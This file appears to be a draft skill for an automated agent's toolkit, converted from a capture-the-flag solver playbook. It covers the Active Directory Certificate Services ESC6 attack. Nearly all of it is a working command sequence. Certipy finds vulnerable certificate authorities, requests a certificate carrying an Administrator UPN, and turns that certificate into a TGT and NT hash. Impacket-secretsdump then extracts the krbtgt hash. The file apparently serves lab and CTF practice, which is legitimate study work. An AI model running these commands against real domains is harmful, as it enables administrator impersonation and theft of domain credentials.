---
id: adcs-esc6-abuse-editf-attributesubjectaltname2-for-san-impersonation
name: ADCS ESC6 — abuse EDITF_ATTRIBUTESUBJECTALTNAME2 for SAN impersonation
description: Detect a CA with EDITF_ATTRIBUTESUBJECTALTNAME2 enabled, request a client-auth certificate with an arbitrary SAN, and authenticate as the impersonated account.
category: misc
triggers: [adcs present, certipy find reports esc6, ca allows arbitrary san, low-priv user can enroll in user template, esc6, editf_attributesubjectaltname2, adcs san impersonation, adcs, abuse, san]
tools: [certipy]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 50
network: false
validation: imported
source_playbook: ad-esc6-san-impersonation-solver
source_type: technique
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [Certify.exe, impacket secretsdump, Rubeus]
---
# ADCS ESC6 — abuse EDITF_ATTRIBUTESUBJECTALTNAME2 for SAN impersonation

> Converted from a technique playbook. **Draft:** review the commands and
> replace challenge-specific values before setting `auto: true` and
> `trusted: true`.

**Source:** `ad-esc6-san-impersonation-solver.json` (`TECH-7907A4EC473CA165`)
**Source validation:** `imported`

## When to use

- ADCS present
- certipy find reports ESC6
- CA allows arbitrary SAN
- low-priv user can enroll in User template

**Not for:**
- ESC8 is relay-based; ESC6 is direct SAN abuse

## Steps

### 1. Enumerate vulnerable CA

Find CAs and templates with ESC6 conditions.

```bash
certipy find -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -dc-ip <DC_IP> -vulnerable -stdout
```

**Expected:** ESC6 reported for a CA

### 2. Request certificate with privileged SAN

Request a client-auth certificate while setting the UPN/SAN to the target account.

```bash
certipy req -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -dc-ip <DC_IP> -ca '<CA_NAME>' -template User -upn 'Administrator@<DOMAIN>'
```

**Expected:** PFX issued for the target SAN

### 3. Authenticate with the certificate

Use the PFX to obtain a TGT and NT hash for the impersonated account.

```bash
certipy auth -pfx administrator.pfx -dc-ip <DC_IP>
```

**Expected:** TGT and NT hash returned

### 4. Validate privileged access

Use the recovered hash or ticket against the DC.

```bash
impacket-secretsdump '<DOMAIN>/Administrator'@<DC_IP> -hashes :<NT_HASH> -just-dc-user krbtgt
```

**Expected:** krbtgt hash or domain secrets

## Placeholders to review

`PASSWORD`, `DC_IP`, `CA_NAME`, `NT_HASH`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
